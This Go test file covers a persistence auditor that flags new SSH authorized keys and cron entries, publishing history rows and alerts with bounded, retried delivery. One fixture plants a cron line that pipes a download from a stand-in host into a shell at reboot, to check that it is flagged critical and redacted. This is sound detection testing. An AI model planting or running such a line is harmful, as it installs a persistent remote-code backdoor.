package persistaudit

import (
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"testing"
	"time"
)

type histRow struct{ typ, severity, key, message string }

// captureSinks registers test sinks and detaches them after the test.
func captureSinks(t *testing.T, ok func() bool) (*[]histRow, *[]Alert) {
	t.Helper()
	var rows []histRow
	var als []Alert
	SetHistorySink(func(typ, severity, key, message string, when time.Time) bool {
		if ok != nil && !ok() {
			return false
		}
		if when.IsZero() {
			t.Errorf("event without a time: %s %s", typ, message)
		}
		rows = append(rows, histRow{typ, severity, key, message})
		return true
	})
	SetNotifySink(func(a Alert) { als = append(als, a) })
	t.Cleanup(func() { SetHistorySink(nil); SetNotifySink(nil) })
	return &rows, &als
}

func quietAuditor(t *testing.T, f *fixture) *auditor {
	a := newAuditor(f.sc, store{dir: filepath.Join(f.root, "state")})
	a.logf = func(string, ...any) {}
	return a
}

func TestFlaggedChangesArePublished(t *testing.T) {
	f := newFixture(t, "alice")
	ka, _ := keyLine("alice", "laptop")
	f.write("home/alice/.ssh/authorized_keys", ka+"\n", 0o600)
	f.write("spool/alice", "0 * * * * php /home/alice/cron.php\n", 0o600)
	rows, als := captureSinks(t, nil)
	a := quietAuditor(t, f)
	f.clock = f.clock.Add(Interval)
	a.scanOnce()
	if len(*rows) != 0 || len(*als) != 0 {
		t.Fatalf("the baseline published: %v %v", *rows, *als)
	}

	kb, _ := keyLine("alice2", "desktop")
	kr, fpr := keyLine("root", "admin@ws")
	f.write("home/alice/.ssh/authorized_keys", kb+"\n", 0o600) // one removed, one added: unflagged
	f.write("root/.ssh/authorized_keys", kr+"\n", 0o600)
	f.write("spool/alice", "0 * * * * php /home/alice/cron.php\n@reboot curl -s http://x.example/a | sh # mysql -psecret\n", 0o600)
	f.clock = f.clock.Add(Interval)
	a.scanOnce()

	var got []string
	for _, r := range *rows {
		got = append(got, r.typ+"/"+r.severity)
		if strings.Contains(r.message, "secret") || strings.Contains(r.message, "curl") {
			t.Errorf("a cron line reached the history: %q", r.message)
		}
	}
	if strings.Join(got, ",") != "persist_cron/critical,persist_ssh_key/warning" {
		t.Fatalf("history rows: %v", *rows)
	}
	if (*rows)[1].key != filepath.Join(f.root, "root/.ssh/authorized_keys")+"|"+fpr {
		t.Errorf("key: %q", (*rows)[1].key)
	}
	if !strings.HasPrefix((*rows)[0].key, filepath.Join(f.root, "spool/alice")+"|line#") {
		t.Errorf("cron key: %q", (*rows)[0].key)
	}
	if len(*als) != 2 || (*als)[0].Account != "alice" || (*als)[0].Severity != "critical" ||
		(*als)[1].Account != "root" || (*als)[1].Severity != "warning" {
		t.Fatalf("alerts: %+v", *als)
	}
	al := (*als)[0]
	if !strings.HasPrefix(al.Reason, "account alice: 1 flagged persistence change: cron_entry added") ||
		al.Extra["critical"] != "1" || len(al.Samples) != 1 {
		t.Errorf("alert: %+v", al)
	}
	for _, s := range append([]string{al.Reason}, al.Samples...) {
		if strings.Contains(s, "secret") {
			t.Errorf("a cron line reached the alert: %q", s)
		}
	}

	// Nothing new: nothing published.
	f.clock = f.clock.Add(Interval)
	a.scanOnce()
	if len(*rows) != 2 || len(*als) != 2 {
		t.Fatalf("an unchanged scan published: %v", *rows)
	}
}

// A store that does not take an event gets it again, in order, at the next
// scan; the notifier is not asked twice.
func TestUnwrittenEventsAreRetried(t *testing.T) {
	f := newFixture(t, "bob")
	f.write("spool/bob", "", 0o600)
	up := false
	rows, als := captureSinks(t, func() bool { return up })
	a := quietAuditor(t, f)
	f.clock = f.clock.Add(Interval)
	a.scanOnce()

	f.write("spool/bob", "@reboot /bin/true\n", 0o600)
	f.clock = f.clock.Add(Interval)
	a.scanOnce()
	f.write("spool/bob", "@reboot /bin/true\n@reboot /bin/false\n", 0o600)
	f.clock = f.clock.Add(Interval)
	a.scanOnce()
	if len(*rows) != 0 || len(a.pending) != 2 || len(*als) != 2 {
		t.Fatalf("rows %v pending %d alerts %d", *rows, len(a.pending), len(*als))
	}
	up = true
	f.clock = f.clock.Add(Interval)
	a.scanOnce()
	if len(*rows) != 2 || len(a.pending) != 0 || len(*als) != 2 {
		t.Fatalf("after recovery: rows %v pending %d alerts %d", *rows, len(a.pending), len(*als))
	}
	if !strings.Contains((*rows)[0].message, "window=") || (*rows)[0].key == (*rows)[1].key {
		t.Errorf("rows out of order or merged: %v", *rows)
	}

	// No sink at all (the webdetector off): kept, bounded.
	SetHistorySink(nil)
	a.pending = nil
	many := make([]event, maxPending+30)
	for i := range many {
		many[i] = event{typ: EventCron, severity: levelWarning, account: "bob", key: fmt.Sprint(i), when: time.Now()}
	}
	a.publish(many[:maxEventsPerScan])
	for i := 0; i < 20; i++ {
		a.publish(many[:maxEventsPerScan])
	}
	if len(a.pending) != maxPending {
		t.Fatalf("pending not bounded: %d", len(a.pending))
	}
}

func TestOneScanIsBounded(t *testing.T) {
	var evs []event
	at := time.Date(2026, 12, 5, 10, 0, 0, 0, time.UTC)
	for i := 0; i < 30; i++ {
		sev := levelWarning
		if i == 29 {
			sev = levelCritical
		}
		evs = append(evs, event{typ: EventCron, severity: sev, account: fmt.Sprintf("u%02d", i), key: fmt.Sprint(i), message: "m", when: at})
	}
	// selectEvents sorts worst first; do the same here.
	evs = append([]event{evs[29]}, evs[:29]...)
	rows := historyRows(evs)
	if len(rows) != maxEventsPerScan+1 {
		t.Fatalf("rows: %d", len(rows))
	}
	more := rows[maxEventsPerScan]
	if more.typ != EventMore || more.severity != levelWarning || !strings.HasPrefix(more.message, "10 more flagged persistence changes") ||
		!strings.Contains(more.message, "u19, u20") || len(more.typ) > 32 {
		t.Errorf("overflow row: %+v", more)
	}
	al := alerts(evs)
	if len(al) != maxAlertsPerScan+1 || al[0].Account != "u29" || al[0].Severity != levelCritical {
		t.Fatalf("alerts: %d %+v", len(al), al[0])
	}
	last := al[maxAlertsPerScan]
	if last.Account != "" || !strings.HasPrefix(last.Reason, "flagged persistence changes on 20 more accounts (20 changes)") {
		t.Errorf("rest: %+v", last)
	}
	for _, typ := range []string{EventSSHKey, EventCron, EventMore} {
		if len(typ) > 32 {
			t.Errorf("%s is longer than a detection_history type may be", typ)
		}
	}
}

func TestWhatIsPublished(t *testing.T) {
	root := map[string]bool{"/root/.ssh/authorized_keys": true}
	cases := []struct {
		c    Change
		want string
	}{
		{Change{Action: ActionAdded, Subject: SubjectSSHKey, Path: "/home/a/.ssh/authorized_keys"}, ""},
		{Change{Action: ActionAdded, Subject: SubjectSSHKey, Path: "/home/a/.ssh/authorized_keys", Flags: []string{"shared", "forced_command"}}, ""},
		{Change{Action: ActionAdded, Subject: SubjectSSHKey, Path: "/home/a/.ssh/authorized_keys", Flags: []string{"known_bad_comment"}}, levelCritical},
		{Change{Action: ActionRemoved, Subject: SubjectSSHKey, Path: "/home/a/.ssh/authorized_keys", Flags: []string{"known_bad_comment"}}, ""},
		{Change{Action: ActionAdded, Subject: SubjectSSHKey, Path: "/root/.ssh/authorized_keys"}, levelWarning},
		{Change{Action: ActionAdded, Subject: SubjectSSHKey, Path: "/root/.ssh/authorized_keys", Flags: []string{"known_bad_comment"}}, levelCritical},
		{Change{Action: ActionAdded, Subject: SubjectSSHKey, Path: "/root/.ssh/authorized_keys", Detail: detailFirstRead}, ""},
		{Change{Action: ActionModified, Subject: SubjectSSHKey, Path: "/root/.ssh/authorized_keys"}, ""},
		{Change{Action: ActionModified, Subject: SubjectSSHFile, Path: "/home/a/.ssh/authorized_keys", Flags: []string{"group_or_world_writable"}}, levelWarning},
		{Change{Action: ActionAdded, Subject: SubjectCronEntry, Path: "/var/spool/cron/a", Flags: []string{"reboot"}}, levelWarning},
		{Change{Action: ActionAdded, Subject: SubjectCronEntry, Path: "/var/spool/cron/a", Flags: []string{"a_flag_from_the_future"}}, levelWarning},
	}
	for i, tc := range cases {
		if got := changeSeverity(tc.c, root); got != tc.want {
			t.Errorf("case %d (%s %s %v): %q, want %q", i, tc.c.Action, tc.c.Subject, tc.c.Flags, got, tc.want)
		}
	}
}

// A sink that panics is a failed write, never the end of the scan.
func TestPanickingSinks(t *testing.T) {
	SetHistorySink(func(string, string, string, string, time.Time) bool { panic("store") })
	SetNotifySink(func(Alert) { panic("notifier") })
	t.Cleanup(func() { SetHistorySink(nil); SetNotifySink(nil) })
	a := &auditor{logf: func(string, ...any) {}}
	a.publish([]event{{typ: EventCron, severity: levelCritical, account: "x", key: "k", message: "m", when: time.Now()}})
	if len(a.pending) != 1 {
		t.Fatalf("pending: %d", len(a.pending))
	}
}

// flagLevels is the one list: every flag the scan writes is in it, and it
// names no flag the scan never writes. (The cfm-admin page's FLAGS is
// pinned to this table by audit-model.test.js.)
func TestFlagLevelsAreEveryWrittenFlag(t *testing.T) {
	var src strings.Builder
	for _, f := range []string{"keys.go", "cron.go", "diff.go"} {
		b, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		src.Write(b)
		src.WriteByte('\n')
	}
	writes := regexp.MustCompile(`Flags = |Flags, "|fl = append\(fl, |return \[\]string\{"`)
	word := regexp.MustCompile(`"([a-z_]+)"`)
	written := map[string]bool{}
	for _, ln := range strings.Split(src.String(), "\n") {
		if strings.HasPrefix(strings.TrimSpace(ln), "//") || !writes.MatchString(ln) {
			continue
		}
		for _, m := range word.FindAllStringSubmatch(ln, -1) {
			written[m[1]] = true
		}
	}
	if len(written) < 8 {
		t.Fatalf("the scrape found too little: %v", written)
	}
	for f := range written {
		if _, ok := flagLevels[f]; !ok {
			t.Errorf("the scan writes the flag %q, flagLevels does not list it", f)
		}
	}
	for f := range flagLevels {
		if !written[f] {
			t.Errorf("flagLevels lists %q, the scan never writes it", f)
		}
	}
}
